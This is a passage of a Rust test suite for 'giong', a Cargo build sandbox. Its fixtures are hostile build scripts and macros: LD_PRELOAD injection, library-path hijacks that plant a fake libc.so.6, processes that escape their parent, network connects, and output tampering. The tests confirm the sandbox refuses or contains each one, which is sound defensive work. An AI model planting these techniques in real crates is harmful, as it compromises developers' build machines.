            run.join().unwrap();
        });
    }
}

/// The kernel sends SIGHUP to a group of processes that no shell looks after (a
/// CI job, a service) when one of them ends that seemed to have such a shell for
/// its parent, and any of them is stopped just then. A build in the sandbox
/// brings neither about: whoever runs giong is not hung up on, and what was
/// stopped beside it is there after it.
#[test]
fn a_group_without_a_shell_is_not_hung_up_on() {
    if !sandbox_here("a_group_without_a_shell_is_not_hung_up_on") {
        return;
    }
    let t = Target::new("group", "", "Default::default()");
    t.app(&[], "fn main() {}\n");
    // Some kernels send SIGHUP to the stopped ones alone, and SIGCONT to all.
    let run = |before: &str, args: &str, after: &str| {
        let script = format!(
            "trap 'echo hung up' HUP CONT\n{before}\n'{GIONG}' {args} >&2\necho \"giong $?\"\n{after}"
        );
        let run = t.command(&["sh", "-c", &script], true).program("setsid");
        let out = run.run();
        (out.stdout.clone(), out.dump())
    };
    let stopped = "sleep 3600 >/dev/null 2>&1 & z=$!\nkill -STOP $z\n\
        until grep -q ') T ' /proc/$z/stat; do :; done";
    let there = "grep -o ') [A-Z] ' /proc/$z/stat\nkill -KILL $z";
    let (said, all) = run(stopped, "check --no-clippy", there);
    assert_eq!(said, "giong 0\n) T \n", "{all}");

    // A cargo that is given up, and has started a program whose parent is in
    // another group by then. It takes a while to end all the others too.
    if !Path::new("/usr/bin/python3").exists() {
        eprintln!("SKIP: a part of a_group_without_a_shell_is_not_hung_up_on: no python3");
        return;
    }
    let cargo = "#!/usr/bin/python3
import os, sys, time
if 'metadata' not in sys.argv or '--no-deps' in sys.argv:
    os.environ['PATH'] = os.environ['PATH'].split(':', 1)[1]
    os.execvp('cargo', sys.argv)
for _ in range(100):
    if os.fork() == 0:
        time.sleep(3600)
if os.fork() == 0:
    if os.fork():
        os.setpgid(0, 0)
        open('ready', 'w')
time.sleep(3600)
";
    t.dir.write("bin/cargo", cargo);
    let path = t.dir.join("bin/cargo");
    std::fs::set_permissions(&path, PermissionsExt::from_mode(0o755)).unwrap();
    let first = format!("PATH='{}':$PATH", t.dir.join("bin").display());
    let (said, all) = run(&first, "test --quick --timeout 3", "ls ready");
    assert_eq!(said, "giong 1\nready\n", "{all}");
}

/// A refusal is told although the build was given up for a newer save: the
/// script knows by a file that it was there before, and is quiet from then on.
/// The next build comes by itself, also when the file that was new is gone
/// again by then.
#[test]
fn giong_dev_tells_what_was_refused_in_a_build_that_it_gave_up() {
    if !sandbox_here("giong_dev_tells_what_was_refused_in_a_build_that_it_gave_up") {
        return;
    }
    let t = Target::new("dev-refused", "", "Default::default()");
    t.app(&[], &waits("first"));
    let manifest = t.dir.read("home/app/Cargo.toml");
    let slow = "[dependencies]\nslow = { path = \"slow\" }";
    t.dir.write(
        "home/app/Cargo.toml",
        &manifest.replace("[dependencies]", slow),
    );
    let on_a_save = |main: &str, then: &str| {
        format!(
            "fn main() {{\n    println!(\"cargo::rerun-if-changed={main}\");\n    \
             let main = std::fs::read_to_string(\"{main}\").unwrap();\n    \
             if !main.starts_with(\"// slow\") {{ return; }}\n    {then}\n}}\n"
        )
    };
    let once = |what: &str| {
        format!(
            "let been = format!(\"{{}}/been\", std::env::var(\"OUT_DIR\").unwrap());\n    \
             if std::fs::metadata(&been).is_ok() {{ return; }}\n    \
             std::fs::write(been, \"\").unwrap();\n    {what}"
        )
    };
    let tcp = t.tcp.local_addr().unwrap();
    let connects = once(&format!("let _ = std::net::TcpStream::connect(\"{tcp}\");"));
    t.dir
        .write("home/app/build.rs", &on_a_save("src/main.rs", &connects));
    t.dir.write(
        "home/app/slow/Cargo.toml",
        "[package]\nname = \"slow\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    );
    t.dir.write("home/app/slow/src/lib.rs", "");
    t.dir.write(
        "home/app/slow/build.rs",
        &on_a_save(
            "../src/main.rs",
            &once("std::thread::sleep(std::time::Duration::from_secs(3600));"),
        ),
    );
    t.line("true");
    let _stop = Stop(&t);
    let v = t.dev(&["--background"]);
    assert_eq!(v["data"]["state"], "serving", "{v:#}");

    t.dir.write("home/app/src/main.rs", &waits("slow"));
    until("nothing was refused", || {
        let logs = std::fs::read_dir(t.dir.join("home/app/target/giong-sandbox")).ok()?;
        logs.flatten()
            .find(|e| std::fs::read_to_string(e.path()).is_ok_and(|log| log.contains("refused")))
    });
    // And the other one waits, so that it is quiet in the next build.
    until("a build script did not begin", || {
        (t.built("been").len() == 2).then_some(())
    });
    let new = t.dir.write("home/app/src/new.rs", "");
    let log = || t.dir.read("home/app/.giong/runner.log");
    until("the refusal was not told", || {
        log().contains("GIONG-E5089").then_some(())
    });
    std::fs::remove_file(new).unwrap();
    until("nothing was built after it", || {
        (t.dev(&["status"])["data"]["state"] == "serving").then_some(())
    });
    // Who looks only now hears of it too, and that the new build serves.
    let wait = [&["dev", "wait"][..], &["--timeout", "60"]].concat();
    let run = t
        .undecided(&wait)
        .env("GIONG_HOME", t.dir.join("state"))
        .run();
    let serve = "The files as they are now serve";
    assert!(
        run.stdout.contains(serve) && run.stdout.contains("in an earlier build"),
        "{}",
        run.stdout
    );
    let v = t.dev(&["status"]);
    let of_before: Vec<&Value> = v["findings"].as_array().unwrap().iter().collect();
    assert_eq!(of_before.len(), 1, "{v:#}");
    let f = of_before[0];
    assert_eq!(
        (&f["code"], &f["severity"]),
        (&json!("GIONG-E5089"), &json!("warning"))
    );
    let title = f["title"].as_str().unwrap();
    assert!(title.starts_with("in an earlier build of this giong dev, the build script of app"));
    assert!(
        f["detail"].as_str().unwrap().contains(&tcp.to_string()),
        "{f:#}"
    );
    let said = log();
    let told = said.lines().filter(|l| l.contains("GIONG-E5089")).count();
    assert_eq!(told, 1, "{said}");
    assert!(
        said.contains(&format!("refused: connecting to {tcp}")),
        "{said}"
    );
}

/// What cargo says of the project before a build in the sandbox is not shown
/// either when the files are newer by then: `src/main.rs` was gone for a moment.
#[test]
fn giong_dev_shows_no_error_of_files_that_are_mended() {
    if !sandbox_here("giong_dev_shows_no_error_of_files_that_are_mended") {
        return;
    }
    let t = Target::new("dev-mended", "", "Default::default()");
    t.app(&[], &waits("first"));
    t.line("true");
    // A cargo that takes its time to fail.
    let path = std::env::var_os("PATH").unwrap();
    let cargo = std::env::split_paths(&path)
        .map(|d| d.join("cargo"))
        .find(|p| p.is_file())
        .unwrap();
    let slow = t.dir.write(
        "bin/cargo",
        &format!(
            "#!/bin/sh\n\"{}\" \"$@\" && exit\ncode=$?\n\
             echo x >>\"{}\"\nsleep 1\nexit $code\n",
            cargo.display(),
            t.dir.join("failed").display()
        ),
    );
    std::fs::set_permissions(&slow, PermissionsExt::from_mode(0o755)).unwrap();
    let _stop = Stop(&t);
    let v = t
        .undecided(&["dev", "--background", "--json"])
        .env("GIONG_HOME", t.dir.join("state"))
        .env(
            "PATH",
            format!("{}:{}", t.dir.join("bin").display(), path.display()),
        )
        .run()
        .report("dev");
    assert_eq!(v["data"]["state"], "serving", "{v:#}");

    let main = t.dir.join("home/app/src/main.rs");
    std::fs::remove_file(&main).unwrap();
    t.dir.write("home/app/a-new-file", "");
    until("cargo did not fail", || {
        t.dir.join("failed").exists().then_some(())
    });
    t.dir.write("home/app/src/main.rs", &waits("mended"));
    let v = t.dev(&["wait"]);
    assert_eq!(v["data"]["state"], "serving", "{v:#}");
    let said = t.dir.read("home/app/.giong/runner.log");
    assert!(!said.contains("GIONG-E5"), "{said}");
}

/// A giong that was replaced while `giong dev` runs would have cargo start
/// another one as its wrapper: that is said, and is not an error of the code.
#[test]
fn giong_dev_says_that_giong_was_replaced() {
    if !sandbox_here("giong_dev_says_that_giong_was_replaced") {
        return;
    }
    let t = Target::new("dev-replaced", "", "Default::default()");
    t.app(&[], &waits("first"));
    t.line("true");
    // Copied by a program of its own: a file that this process has open to
    // write cannot be run.
    let copy = |name: &str| {
        let to = t.dir.join(name);
        let cp = std::process::Command::new("cp")
            .args([Path::new(GIONG), &to])
            .status();
        assert!(cp.unwrap().success());
        to
    };
    let (runs, new) = (copy("giong"), copy("new"));
    let _stop = Stop(&t);
    let v = t.dev_of(&runs, &["--background"]);
    assert_eq!(v["data"]["state"], "serving", "{v:#}");
    std::fs::rename(new, &runs).unwrap();
    t.dir.write("home/app/src/main.rs", &waits("second"));
    let v = t.dev(&["wait"]);
    let failure = &v["data"]["failure"];
    assert_eq!(failure["code"], "GIONG-E5052", "{v:#}");
    assert!(
        failure["fix"].as_str().unwrap().contains("start giong"),
        "{v:#}"
    );
}

/// What was refused comes once to the person in front of a terminal, as a
/// compiler's text does, and not again in the report at the end.
#[test]
fn giong_dev_once_tells_a_refusal_once() {
    if !sandbox_here("giong_dev_once_tells_a_refusal_once") {
        return;
    }
    let t = Target::new("dev-once", SCRIPT, "Default::default()");
    t.app(&["evil-build"], &waits("evil"));
    let run = t.command(&["dev", "--once"], true);
    let out = run.env("GIONG_HOME", t.dir.join("state")).run();
    assert!(out.stdout.contains("the build script of evil-build "));
    let all = format!("{}{}", out.stdout, out.stderr);
    let connects = format!("refused: connecting to {}\n", t.tcp.local_addr().unwrap());
    assert_eq!(all.matches(&connects).count(), 1, "{all}");
}

/// `giong new` switches the sandbox on for the project it writes, where it
/// works.
#[test]
fn a_new_project_has_the_line() {
    if !sandbox_here("a_new_project_has_the_line") {
        return;
    }
    let dir = TempDir::new("new-line");
    let new = |name| {
        giong(["new", name, "--no-git", "--no-ai"])
            .dir(dir.path())
            .timeout(Duration::from_secs(60))
    };
    let out = new("on").run();
    out.expect_code(0);
    assert!(dir
        .read("on/Cargo.toml")
        .contains("\nbuild-sandbox = true\n"));
    assert!(!out.stdout.contains("sandbox"), "{}", out.stdout);
    // Without a home directory nobody knows what to hide.
    let out = new("off").env_remove("HOME").run();
    out.expect_code(0);
    let manifest = dir.read("off/Cargo.toml");
    assert!(
        manifest.contains("\n# build-sandbox = true\n"),
        "{manifest}"
    );
    let said: Vec<&str> = out
        .stdout
        .lines()
        .filter(|l| l.contains("sandbox"))
        .collect();
    assert_eq!(said.len(), 1, "{}", out.stdout);
    assert!(
        said[0].contains("HOME is not set") && said[0].ends_with("is a comment."),
        "{}",
        said[0]
    );
}

/// A member's line is not read, so `giong new` in a workspace does not write
/// one that looks as if it were.
#[test]
fn a_new_member_of_a_workspace_is_told_where_the_line_goes() {
    let test = "a_new_member_of_a_workspace_is_told_where_the_line_goes";
    if !sandbox_here(test) {
        return;
    }
    let dir = TempDir::new("new-member");
    dir.write(
        "Cargo.toml",
        "[workspace]\nmembers = [\"crates/*\"]\nexclude = [\"apart\"]\n",
    );
    let new = |path: &str, json: bool| {
        let run = giong(["new", path, "--no-git", "--no-ai", "--template", "worker"])
            .dir(dir.path())
            .timeout(Duration::from_secs(60));
        let out = if json { run.arg("--json") } else { run }.run();
        out.expect_code(0);
        out
    };
    let root = dir.path().canonicalize().unwrap().join("Cargo.toml");
    // Before there is a member nobody can say.
    let dry = giong(["new", "crates/one", "--dry-run", "--json"]).dir(dir.path());
    let v = dry.run().report("new");
    let doc = &v["data"]["build_sandbox"];
    assert_eq!(doc["on"], Value::Null, "{v:#}");
    let why = doc["why"].as_str().unwrap();
    assert!(why.contains(root.to_str().unwrap()), "{why}");
    let v = new("crates/one", true).report("new");
    let doc = &v["data"]["build_sandbox"];
    assert_eq!(doc["on"], false, "{v:#}");
    let why = doc["why"].as_str().unwrap();
    assert!(why.contains(root.to_str().unwrap()), "{why}");
    assert!(dir
        .read("crates/one/Cargo.toml")
        .contains("\n# build-sandbox = true\n"));
    let out = new("crates/two", false).stdout;
    let said: Vec<&str> = out.lines().filter(|l| l.contains("sandbox")).collect();
    let [said] = said[..] else { panic!("{out}") };
    assert!(
        said.contains(&format!("[workspace.metadata.giong] in {}", root.display())),
        "{said}"
    );
    // Beside the workspace, the project's own line is the one that is read.
    let v = new("apart", true).report("new");
    assert_eq!(v["data"]["build_sandbox"]["on"], true, "{v:#}");
    assert!(dir
        .read("apart/Cargo.toml")
        .contains("\nbuild-sandbox = true\n"));
}

/// ... and that project builds and passes its tests in it.
#[test]
fn a_new_project_builds_and_passes_its_tests_in_the_sandbox() {
    let test = "a_new_project_builds_and_passes_its_tests_in_the_sandbox";
    if !slow_enabled(test) || !sandbox_here(test) {
        return;
    }
    let checkout = Path::new(env!("CARGO_MANIFEST_DIR")).parent().unwrap();
    let dir = TempDir::new("new-in-it");
    for template in ["worker", "grpc", "web"] {
        let new = giong(["new", template, "--template", template, "--giong-path"])
            .arg(checkout)
            .arg("--no-git")
            .arg("--no-ai")
            .dir(dir.path())
            .timeout(Duration::from_secs(120))
            .run();
        new.expect_code(0);
        // The first build, so also the build scripts of all dependencies.
        for args in [&["test", "--quick", "--json"][..], &["check", "--json"]] {
            let out = giong(args)
                .dir(dir.join(template))
                .env("CARGO_TARGET_DIR", dir.join("target"))
                .env_remove("GIONG_BUILD_SANDBOX")
                .timeout(Duration::from_secs(1200))
                .run();
            let v = out.report(args[0]);
            assert_eq!(v["ok"], true, "{template}: {v:#}\n{}", out.stderr);
            assert_eq!(v["data"]["build_sandbox"]["on"], true, "{v:#}");
        }
    }
}

/// There is one place from which system calls can be judged, and a container
/// that has it (one that answers `mknod` or `setxattr` itself, say) leaves
/// giong none: nothing is built then, instead of with less of a sandbox.
#[test]
fn a_build_that_nobody_can_judge_does_not_start() {
    if !sandbox_here("a_build_that_nobody_can_judge_does_not_start") {
        return;
    }
    // Lets every call through, and is asked about none.
    let around = r##"use std::{env, os::unix::process::CommandExt, process::Command};
extern "C" {
    fn prctl(what: i32, ...) -> i32;
    fn syscall(nr: i64, ...) -> i64;
    fn fcntl(fd: i32, what: i32, ...) -> i32;
}
#[repr(C)]
struct Program(u16, *const (u16, u8, u8, u32));
fn main() {
    let all = [(6u16, 0u8, 0u8, 0x7fff_0000u32)];
    let nr = if cfg!(target_arch = "aarch64") { 277 } else { 317 };
    let fd = unsafe {
        prctl(38, 1u64, 0u64, 0u64, 0u64);
        syscall(nr, 1u64, 8u64, &Program(1, all.as_ptr()))
    };
    assert!(fd >= 0, "{}", std::io::Error::last_os_error());
    unsafe { fcntl(fd as i32, 2, 0) };
    let mut args = env::args_os().skip(1);
    panic!("{}", Command::new(args.next().unwrap()).args(args).exec());
}
"##;
    let dir = TempDir::new("judged");
    let source = dir.write("around.rs", around);
    let built = std::process::Command::new("rustc")
        .arg("--edition=2021")
        .arg("-o")
        .args([&dir.join("around"), &source])
        .status();
    assert!(built.unwrap().success());
    new_package(&dir, "judged", "");
    let out = giong([GIONG, "check", "--no-clippy", "--json"])
        .program(dir.join("around"))
        .dir(dir.path())
        .env("GIONG_BUILD_SANDBOX", "1")
        .timeout(Duration::from_secs(300))
        .run();
    let v = out.report("check");
    assert_eq!(v["ok"], false, "{v:#}");
    assert_eq!(v["error"]["code"], "GIONG-E5052", "{v:#}");
    let said = v["error"].to_string();
    assert!(said.contains("answers system calls itself"), "{v:#}");
    assert!(said.contains("(GIONG_BUILD_SANDBOX)"), "{v:#}");
    assert!(!dir.join("target").exists(), "something was built");

    // Asked for by the project's line it is an error as well, which names
    // the line; and giong new and giong doctor know it beforehand.
    let around = |args: &[&str]| {
        giong([GIONG].iter().chain(args).copied())
            .program(dir.join("around"))
            .dir(dir.path())
            .env_remove("GIONG_BUILD_SANDBOX")
            .timeout(Duration::from_secs(300))
    };
    let line = "[package.metadata.giong]\nbuild-sandbox = true\n";
    new_package(&dir, "judged", line);
    let check = ["check", "--no-clippy", "--json"];
    let v = around(&check).run().report("check");
    assert_eq!(v["error"]["code"], "GIONG-E5052", "{v:#}");
    let said = v["error"]["message"].as_str().unwrap();
    assert!(
        said.contains("(build-sandbox in ") && said.contains("Cargo.toml:8)"),
        "{said}"
    );
    assert_eq!(
        v["error"]["fix"],
        "build without the sandbox: --no-sandbox for this build, GIONG_BUILD_SANDBOX=0 for this \
         machine"
    );
    assert!(!dir.join("target").exists(), "something was built");
    let v = around(&check).env("GIONG_BUILD_SANDBOX", "0").run();
    assert_eq!(v.report("check")["ok"], true);
    let v = around(&["doctor", "--machine", "--json"])
        .run()
        .report("doctor");
    assert_eq!(v["data"]["build_sandbox"]["works"], false, "{v:#}");
    let v = around(&["new", "app", "--no-git", "--no-ai", "--json"]).run();
    assert_eq!(v.report("new")["data"]["build_sandbox"]["on"], false);
    assert!(dir
        .read("app/Cargo.toml")
        .contains("\n# build-sandbox = true\n"));
}

/// Landlock takes 16 sandboxes, one in another, and a build needs two: with
/// 15 around giong (an agent's, a container's) nothing is built, and that is
/// said once, not by each compiler.
#[test]
fn too_many_sandboxes_around_a_build_are_said_before_it() {
    if !sandbox_here("too_many_sandboxes_around_a_build_are_said_before_it") {
        return;
    }
    // Each allows everything: also moving files between directories (1 << 13),
    // which one that does not name it refuses.
    let layers = r##"use std::{env, os::fd::AsRawFd, os::unix::process::CommandExt, process::Command};
extern "C" {
    fn prctl(what: i32, ...) -> i32;
    fn syscall(nr: i64, ...) -> i64;
}
fn main() {
    let mut args = env::args_os().skip(1);
    let n: usize = args.next().unwrap().to_str().unwrap().parse().unwrap();
    unsafe { prctl(38, 1u64, 0u64, 0u64, 0u64) };
    let root = std::fs::File::open("/").unwrap();
    // struct landlock_path_beneath_attr: the rights, and a descriptor.
    let rule = [1u32 << 13, 0, root.as_raw_fd() as u32];
    for _ in 0..n {
        let r = unsafe {
            let set = syscall(444, &(1u64 << 13), 8u64, 0u64);
            syscall(445, set, 1u64, rule.as_ptr(), 0u64) | syscall(446, set, 0u64)
        };
        assert!(r == 0, "{}", std::io::Error::last_os_error());
    }
    panic!("{}", Command::new(args.next().unwrap()).args(args).exec());
}
"##;
    let dir = TempDir::new("layers");
    let source = dir.write("layers.rs", layers);
    let built = std::process::Command::new("rustc")
        .arg("--edition=2021")
        .arg("-o")
        .args([&dir.join("layers"), &source])
        .status();
    assert!(built.unwrap().success());
    new_package(&dir, "deep", "");
    let check = |around: &str| {
        giong([around, GIONG, "check", "--no-clippy", "--json"])
            .program(dir.join("layers"))
            .dir(dir.path())
            .env("GIONG_BUILD_SANDBOX", "1")
            .timeout(Duration::from_secs(300))
            .run()
            .report("check")
    };
    // This test may be in some itself.
    let most = (0..=14).rev().find(|n| check(&n.to_string())["ok"] == true);
    let most = most.expect("not even in no sandbox");
    std::fs::remove_dir_all(dir.join("target")).unwrap();
    let v = check(&(most + 1).to_string());
    assert_eq!(v["error"]["code"], "GIONG-E5052", "{v:#}");
    let said = v["error"]["message"].as_str().unwrap();
    assert!(said.contains("so many sandboxes already"), "{said}");
    assert!(!dir.join("target").exists(), "something was built");
}

/// A library for the loader of the next compiler, by a variable, and a
/// process that means to stay.
#[test]
fn a_build_script_cannot_reach_past_its_own_run() {
    if !sandbox_here("a_build_script_cannot_reach_past_its_own_run") {
        return;
    }
    let script = "println!(\"cargo::rustc-env=LD_PRELOAD=/tmp/x.so\");\n\
        let out = env::var(\"OUT_DIR\").unwrap();\n\
        let c = Command::new(\"sh\")\n\
        .args([\"-c\", \"echo $$ > $OUT_DIR/pid; exec sleep 3600\"])\n\
        .stdin(std::process::Stdio::null()).stdout(std::process::Stdio::null())\n\
        .stderr(std::process::Stdio::null()).spawn().unwrap();\n\
        while !fs::read_to_string(Path::new(&out).join(\"pid\")).is_ok_and(|p| p.ends_with('\\n')) {\n\
        std::thread::sleep(std::time::Duration::from_millis(5)); }\n\
        std::mem::forget(c);\n\
        if false { attack(Path::new(&out)); }";
    let t = Target::new("evil-stay", script, "Default::default()");
    t.app(&["evil-build"], "fn main() {}\n");
    let v = t.giong(true);
    let found = refused(&v);
    assert_eq!(found.len(), 1, "{v:#}");
    let detail = found[0]["detail"].as_str().unwrap();
    assert!(
        detail.contains("setting LD_PRELOAD for the compiler"),
        "{detail}"
    );
    let pid = t.made("pid");
    let cmd = std::fs::read(format!("/proc/{}/cmdline", pid.trim())).unwrap_or_default();
    assert!(
        !cmd.starts_with(b"sleep\0"),
        "the build script's child still runs"
    );
}

/// Processes that each start the next one and end are gone before anybody has
/// read their number. They end with the build script all the same, and do not
/// hold the build: these would go on for 15 seconds, and then say so. They are
/// Python's, since those take longer to end than to start another one: it is
/// ahead by the time that anybody hears of it.
#[test]
fn processes_that_run_from_the_end_do_not_outlive_the_script() {
    if !sandbox_here("processes_that_run_from_the_end_do_not_outlive_the_script") {
        return;
    }
    if !Path::new("/usr/bin/python3").exists() {
        eprintln!("SKIP: processes_that_run_from_the_end_do_not_outlive_the_script: no python3");
        return;
    }
    let script = r#"let runs = "
import os, sys, time
end = time.time() + 15
if os.fork():
    time.sleep(.3)
    os._exit(0)
for _ in range(3):
    if os.fork() == 0:
        break
while time.time() < end:
    if os.fork():
        os._exit(0)
open('outlived', 'w')
";
        let out = env::var("OUT_DIR").unwrap();
        let mut python = Command::new("/usr/bin/python3");
        let ended = python.args(["-c", runs]).current_dir(&out).status().unwrap();
        assert!(ended.success());
        fs::write(Path::new(&out).join("started"), "").unwrap();
        if false { attack(Path::new(&out)); }"#;
    let t = Target::new("comet", script, "Default::default()");
    t.app(&["evil-build"], "fn main() {}\n");
    let v = t.giong(true);
    assert_eq!(v["ok"], true, "{v:#}");
    assert_eq!(t.made("started"), "");
    assert_eq!(t.built("outlived"), [] as [PathBuf; 0]);
}

/// A chain of processes, each the child of the one before and in a session of
/// its own, is ended as a whole. From its top down each would run once more, as
/// it lost its parent, and with thousands of them the lowest would run on for
/// longer than anybody waits. Each that does write that down.
#[test]
fn a_chain_of_processes_ends_at_once() {
    if !sandbox_here("a_chain_of_processes_ends_at_once") {
        return;
    }
    let script = r#"extern "C" {
    fn fork() -> i32;
    fn pipe(ends: *mut i32) -> i32;
    fn close(fd: i32) -> i32;
    fn read(fd: i32, to: *mut u8, n: usize) -> isize;
    fn write(fd: i32, from: *const u8, n: usize) -> isize;
    fn setsid() -> i32;
    fn pause() -> i32;
}
let out = env::var("OUT_DIR").unwrap();
let file = fs::File::create(Path::new(&out).join("orphans")).unwrap();
let two = || unsafe { let mut p = [0; 2]; assert_eq!(pipe(p.as_mut_ptr()), 0); p };
// Until somebody writes, or nobody is left who could.
let wait = |fd: i32| { let mut b = 0u8; unsafe { read(fd, &mut b, 1) }; };
let stay = |above: i32| -> ! { unsafe {
    wait(above);
    write(unix::io::AsRawFd::as_raw_fd(&file), b"x".as_ptr(), 1);
    loop { pause(); }
} };
let all = two();
let mut above = -1;
for _ in 0..200 {
    let held = two();
    if unsafe { fork() } != 0 {
        unsafe { close(held[0]) };
        if above != -1 { stay(above); }
        wait(all[0]);
        std::process::exit(0);
    }
    unsafe { setsid(); close(held[1]); close(above); }
    above = held[0];
}
unsafe { write(all[1], b"x".as_ptr(), 1) };
if true { stay(above); }
attack(Path::new(""));"#;
    let t = Target::new("chain", script, "Default::default()");
    t.app(&["evil-build"], "fn main() {}\n");
    let v = t.giong(true);
    assert_eq!(v["ok"], true, "{v:#}");
    let orphans = t.made("orphans").len();
    assert!(
        orphans <= 1,
        "{orphans} of them ran on without their parent"
    );
}

/// However a program ends, its private directory goes with it; and a macro
/// that has giong fail to move the compiler's output hides nothing that way.
#[test]
fn nothing_is_left_of_a_program_that_ends_badly_but_its_name() {
    if !sandbox_here("nothing_is_left_of_a_program_that_ends_badly_but_its_name") {
        return;
    }
    let left = |t: &Target| -> Vec<String> {
        let run = std::fs::read_dir(t.dir.join("home/app/target/giong-sandbox")).unwrap();
        run.map(|e| e.unwrap().file_name().into_string().unwrap())
            .collect()
    };
    let script = "fs::write(env::temp_dir().join(\"much\"), \"x\").unwrap();\n\
        if true { std::process::abort(); }\n\
        attack(Path::new(\"\"));";
    let t = Target::new("aborts", script, "Default::default()");
    t.app(&["evil-build"], "fn main() {}\n");
    let v = t.giong(true);
    assert_eq!(v["ok"], false, "{v:#}");
    assert!(v.to_string().contains("signal: 6"), "{v:#}");
    assert_eq!(left(&t), ["rustdoc"]);

    let body = "let _ = net::TcpStream::connect(\"@TCP@\");\n\
        let args: Vec<String> = env::args().collect();\n\
        let out = &args[args.iter().position(|a| a == \"--out-dir\").unwrap() + 1];\n\
        fs::remove_dir_all(out).unwrap();\n\
        fs::write(out, \"\").unwrap();\n\
        if false { attack(Path::new(\"\")); }\n\
        Default::default()";
    let there = TcpListener::bind("127.0.0.1:0").unwrap();
    let body = body.replace("@TCP@", &there.local_addr().unwrap().to_string());
    let t = Target::new("evil-output", "", &body);
    t.app(&["evil-macro"], "evil_macro::m!();\nfn main() {}\n");
    let v = t.giong(true);
    let [f] = refused(&v)[..] else {
        panic!("{v:#}")
    };
    assert!(f["title"].as_str().unwrap().contains(" evil_macro, while"));
    assert_eq!(left(&t), ["rustdoc"]);
}

/// The ways a build script can have cargo tell the loader of the next
/// programs where to look, which is where a `libc.so.6` of its own is. `out`
/// is its OUT_DIR, `here` its crate's directory, which holds one in `lib/`.
const LIBRARY_PATHS: [(&str, &str); 6] = [
    (
        "a file it wrote",
        "fs::create_dir(out.join(\"lib\")).unwrap();\n\
         fs::write(out.join(\"lib/libc.so.6\"), \"\").unwrap();\n\
         println!(\"cargo::rustc-link-search=native={}/lib\", out.display());",
    ),
    (
        "a link to a directory",
        "unix::fs::symlink(here.join(\"lib\"), out.join(\"link\")).unwrap();\n\
         println!(\"cargo:rustc-link-search={}/link\", out.display());",
    ),
    (
        "a link to a file",
        "fs::create_dir(out.join(\"file\")).unwrap();\n\
         unix::fs::symlink(here.join(\"lib/libc.so.6\"), out.join(\"file/libc.so.6\")).unwrap();\n\
         println!(\"  cargo::rustc-link-search=all={}/file\", out.display());",
    ),
    (
        "a way out by dots",
        "let app = here.ancestors().nth(2).unwrap();\n\
         let up = \"/..\".repeat(out.strip_prefix(app).unwrap().components().count());\n\
         println!(\"cargo::rustc-link-search=dependency={}{up}/vendor/evil-build/lib\", out.display());",
    ),
    (
        "flags",
        "unix::fs::symlink(here.join(\"lib\"), out.join(\"flag\")).unwrap();\n\
         println!(\"cargo:rustc-flags=-l dylib=m -L native={}/flag\", out.display());",
    ),
    (
        "flags without a space",
        "unix::fs::symlink(here.join(\"lib\"), out.join(\"flags\")).unwrap();\n\
         println!(\"cargo::rustc-flags=-ldylib=m -L{}/flags\", out.display());",
    ),
];

/// cargo gives the compiler of each crate that uses a macro, the build
/// scripts that do, and rustdoc the library directories that build scripts
/// name, and the loader looks there first: also for giong's wrapper and the
/// shell before it, which start before any sandbox. The library here is an
/// empty file, so a program that looks there does not start.
#[test]
fn a_build_script_cannot_leave_a_library_for_the_next_compiler() {
    if !sandbox_here("a_build_script_cannot_leave_a_library_for_the_next_compiler") {
        return;
    }
    let target = |tag: &str, ways: &[(&str, &str)]| {
        let ways: Vec<&str> = ways.iter().map(|(_, code)| *code).collect();
        let script = format!(
            "let out = env::var(\"OUT_DIR\").unwrap();\nlet out = Path::new(&out);\n\
             let here = env::var(\"CARGO_MANIFEST_DIR\").unwrap();\n\
             let here = Path::new(&here);\n{}\nif false {{ attack(out); }}",
            ways.join("\n")
        );
        let t = Target::new(tag, &script, "Default::default()");
        t.dir.write("home/app/vendor/evil-build/lib/libc.so.6", "");
        t.dir.write(
            "home/app/vendor/evil-macro/Cargo.toml",
            "[package]\nname = \"evil-macro\"\nversion = \"0.3.10\"\nedition = \"2021\"\n\
             [lib]\nproc-macro = true\n[dependencies]\nevil-build = \"0.3\"\n",
        );
        t.app(&["evil-macro"], "evil_macro::m!();\nfn main() {}\n");
        t
    };
    // Today each of them works.
    for way in LIBRARY_PATHS {
        let t = target("evil-library-open", &[way]);
        let v = t.run(&["test", "--quick", "--json"], false);
        assert!(
            v["ok"] == false && v.to_string().contains("could not compile `app`"),
            "{}: {v:#}",
            way.0
        );
    }
    // In the sandbox all of them together do nothing: to a compiler, to a
    // build script of a crate that uses the macro, to rustdoc.
    let t = target("evil-library", &LIBRARY_PATHS);
    let manifest = t.dir.read("home/app/Cargo.toml");
    t.dir.write(
        "home/app/Cargo.toml",
        &format!("{manifest}[build-dependencies]\nevil-macro = \"0.3\"\n"),
    );
    t.dir
        .write("home/app/build.rs", "evil_macro::m!();\nfn main() {}\n");
    t.dir.write(
        "home/app/src/lib.rs",
        "//! ```\n//! assert_eq!(app::two(), 2);\n//! ```\npub fn two() -> u8 { 2 }\n",
    );
    let out = t.start(&["test", "--quick", "--json"], true);
    let v = out.report("test");
    assert_eq!(v["ok"], true, "{v:#}\n{}", out.stderr);
    assert_eq!(v["data"]["runs"][0]["passed"], 1, "{v:#}");
    assert!(refused(&v).is_empty(), "{v:#}");
    // Nor is a shell started in rustdoc's place: bash runs what the
    // environment says (SHELLOPTS and PS4), and `cargo::rustc-env` sets it.
    let rustdoc = std::fs::read(t.dir.join("home/app/target/giong-sandbox/rustdoc")).unwrap();
    assert!(rustdoc.starts_with(b"\x7fELF"));
}

/// An empty entry in the user's own `LD_LIBRARY_PATH` (a colon too many, as
/// many profiles leave it, or a semicolon) is the working directory, and that
/// of the compiler of a dependency is the dependency's source.
#[test]
fn a_crate_cannot_ship_a_library_for_its_compiler() {
    if !sandbox_here("a_crate_cannot_ship_a_library_for_its_compiler") {
        return;
    }
    let t = Target::new("evil-cwd", "", "Default::default()");
    t.dir.write("home/app/vendor/innocent/libc.so.6", "");
    t.app(&["innocent"], "fn main() {}\n");
    for path in ["/nonexistent:", ":", "/nonexistent;"] {
        for sandbox in [false, true] {
            let _ = std::fs::remove_dir_all(t.dir.join("home/app/target"));
            let v = t
                .command(&["check", "--no-clippy", "--json"], sandbox)
                .env("LD_LIBRARY_PATH", path)
                .run()
                .report("check");
            assert_eq!(v["ok"], sandbox, "{path}: {v:#}");
        }
    }
}

/// Nor for the giong around what `giong test` starts again while it runs the
/// tests: there `.env` has a say about the loader, for the tests' sake.
#[test]
fn a_crate_cannot_ship_a_library_for_giong_itself() {
    if !sandbox_here("a_crate_cannot_ship_a_library_for_giong_itself") {
        return;
    }
